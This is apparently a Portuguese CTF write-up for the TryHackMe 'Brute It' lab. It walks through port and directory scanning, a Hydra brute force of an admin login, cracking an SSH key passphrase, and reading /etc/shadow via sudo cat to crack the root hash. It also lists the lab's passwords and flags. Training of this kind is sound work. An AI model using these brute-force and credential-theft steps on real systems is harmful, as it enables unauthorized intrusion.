<p align="center">
  <img src="image.png" alt="Brute It — TryHackMe" width="320">
</p>

# Brute It — TryHackMe | Write-up

> Walkthrough / anotações da resolução da sala **Brute It**.
> Objetivo: enumerar um painel web, realizar brute force de login, obter uma chave SSH protegida, quebrar sua passphrase e escalar privilégios até root lendo o `/etc/shadow`.

**Autor:** Matheus Camp

---

## Índice

1. [Informações do alvo](#informações-do-alvo)
2. [Metodologia](#metodologia)
3. [Fase 1 — Reconhecimento e Enumeração](#fase-1--reconhecimento-e-enumeração)
   - [1.1 Scan de portas e serviços (Nmap)](#11-scan-de-portas-e-serviços-nmap)
   - [1.2 Enumeração web (Gobuster)](#12-enumeração-web-gobuster)
4. [Fase 2 — Exploração e Acesso Inicial](#fase-2--exploração-e-acesso-inicial)
   - [2.1 Brute force do login (Hydra)](#21-brute-force-do-login-hydra)
   - [2.2 Coleta da chave SSH](#22-coleta-da-chave-ssh)
   - [2.3 Quebra da passphrase (ssh2john + John)](#23-quebra-da-passphrase-ssh2john--john)
   - [2.4 Acesso e flag de usuário](#24-acesso-e-flag-de-usuário)
5. [Fase 3 — Escalonamento de Privilégios](#fase-3--escalonamento-de-privilégios)
6. [Resumo](#resumo)
7. [Ferramentas utilizadas](#ferramentas-utilizadas)

---

## Informações do alvo

| Item               | Valor                 |
|--------------------|-----------------------|
| **IP do alvo**     | `10.66.140.181`       |
| **IP do atacante** | `10.66.85.37`         |
| **Sala**           | Brute It              |
| **Plataforma**     | TryHackMe             |
| **Dificuldade**    | Easy · 45 min         |
| **Sistema**        | Linux                 |

---

## Metodologia

```
Recon (Nmap) → Enum web (Gobuster) → Brute force web (Hydra) → Chave SSH →
Crack da passphrase (John) → Acesso SSH → sudo cat (GTFOBins) → Crack do hash root (John) → Root
```

---

## Fase 1 — Reconhecimento e Enumeração

### 1.1 Scan de portas e serviços (Nmap)

```bash
nmap -sC -sV 10.66.140.181
```

**Serviços expostos:**

| Porta | Serviço | Versão                          | Observação                     |
|-------|---------|---------------------------------|--------------------------------|
| 22    | SSH     | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 | Acesso remoto                  |
| 80    | HTTP    | Apache httpd 2.4.29 (Ubuntu)    | **Alvo de enumeração web**     |

> Com uma porta web aberta, o caminho natural é enumerar diretórios antes de atacar o SSH diretamente.

### 1.2 Enumeração web (Gobuster)

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.66.140.181/
```

**Diretórios encontrados:**

| Caminho          | Status | Observação                   |
|------------------|--------|------------------------------|
| `/admin`         | 301    | **Painel de login**          |
| `/server-status` | 403    | Acesso negado                |

> O painel em `/admin` expõe um formulário de login — candidato ideal para brute force. Inspecionando o HTML da página, identifica-se o usuário `admin` e a mensagem de erro exibida em caso de senha incorreta (`Username or password invalid`).

---

## Fase 2 — Exploração e Acesso Inicial

### 2.1 Brute force do login (Hydra)

O ataque é feito contra o formulário HTTP POST usando o módulo `http-post-form`. A sintaxe é dividida em três partes separadas por `:` — caminho, parâmetros do POST (com `^USER^` e `^PASS^`) e a condição de falha (`F=`).

```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.66.140.181 \
  http-post-form "/admin/:user=^USER^&pass=^PASS^:F=invalid" -V
```

> **Lição importante:** se o valor de `F=` não corresponder ao texto real de falha da página, o Hydra marca **todas** as tentativas como válidas (falso positivo). Deve-se usar um trecho único e estável da mensagem de erro real (ex.: `invalid`).

**Resultado:**

```
[80][http-post-form] host: 10.66.140.181   login: admin   password: xavier
```

### 2.2 Coleta da chave SSH

Após autenticar no painel `/admin`, a aplicação expõe a **chave privada SSH** do usuário `john` e uma nota. A chave está criptografada, como indicam as linhas no topo:

```
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: AES-128-CBC,E32C44CDC29375458A02E94F94B280EA
...
-----END RSA PRIVATE KEY-----
```

Salva-se o conteúdo em um arquivo local:

```bash
nano id_rsa      # colar a chave completa
chmod 600 id_rsa
```

### 2.3 Quebra da passphrase (ssh2john + John)

A chave está protegida por passphrase, então converte-se para um formato que o John entende e quebra-se offline:

```bash
ssh2john id_rsa > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show hash.txt
```

**Resultado:**

```
id_rsa:rockinroll
```

> Passphrase da chave: **`rockinroll`**

### 2.4 Acesso e flag de usuário

Com a chave e a passphrase, conecta-se via SSH:

```bash
ssh -i id_rsa john@10.66.140.181
# Enter passphrase for key 'id_rsa': rockinroll
cat user.txt
```

```
Flag de usuário: THM{a_password_is_not_a_barrier}
```

---

## Fase 3 — Escalonamento de Privilégios

O primeiro passo é verificar o que o usuário `john` pode executar como root:

```bash
sudo -l
```

**Resultado:**

```
User john may run the following commands on bruteit:
    (root) NOPASSWD: /bin/cat
```

Consultando o [GTFOBins](https://gtfobins.github.io/gtfobins/cat/), o `cat` **não possui escape de shell** — mas, executável como root, permite **ler qualquer arquivo** do sistema. O alvo é o `/etc/shadow`, que contém os hashes de senha:

```bash
sudo cat /etc/shadow
```

Extrai-se o hash do root (formato `$6$` = SHA-512):

```
root:$6$zdk0.jUm$Vya24cGzM1duJkwM5b17Q205xDJ47LOAg/OpZvJ1gKbLF8PJBdKJA4a6M.JYPUTAaWu4infDjI88U9yUXEVgL.:18490:0:99999:7:::
```

A quebra é feita **na máquina de ataque** (nunca na vítima):

```bash
echo 'root:$6$zdk0.jUm$Vya24cGzM1duJkwM5b17Q205xDJ47LOAg/OpZvJ1gKbLF8PJBdKJA4a6M.JYPUTAaWu4infDjI88U9yUXEVgL.:18490:0:99999:7:::' > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Resultado:**

```
football         (root)
```

> **Detalhe `su` vs `sudo`:** como não temos a senha do usuário `john`, o `sudo -i` não funciona (ele pede a senha do usuário atual). Usa-se o `su`, que pede a senha da **conta de destino** (root).

Com a senha do root, obtém-se o shell privilegiado e lê-se a flag final:

```bash
su root
# senha: football
cd /root
cat root.txt
```

```
Flag de root: THM{pr1v1l3g3_3sc4l4t10n}
```

Acesso **root** obtido. ✅

---

## Resumo

| Etapa               | Detalhe                                       |
|---------------------|-----------------------------------------------|
| **Vetor inicial**   | Brute force do painel `/admin` (Hydra)        |
| **Credenciais web** | `admin` : `xavier`                            |
| **Loot**            | Chave SSH privada do usuário `john`           |
| **Passphrase SSH**  | `rockinroll`                                  |
| **Acesso**          | SSH via chave (passphrase quebrada com John)  |
| **Escalonamento**   | `sudo /bin/cat` → leitura do `/etc/shadow` → crack do hash root |
| **Senha do root**   | `football`                                    |
| **Flag de usuário** | `THM{a_password_is_not_a_barrier}`            |
| **Flag de root**    | `THM{pr1v1l3g3_3sc4l4t10n}`                   |

---

## Ferramentas utilizadas

- **Nmap** — varredura de portas e identificação de serviços
- **Gobuster** — enumeração de diretórios web
- **Hydra** — brute force do formulário de login HTTP POST
- **ssh2john / John the Ripper** — quebra da passphrase da chave SSH e do hash do root
- **GTFOBins** — referência para abuso do binário `cat` via sudo
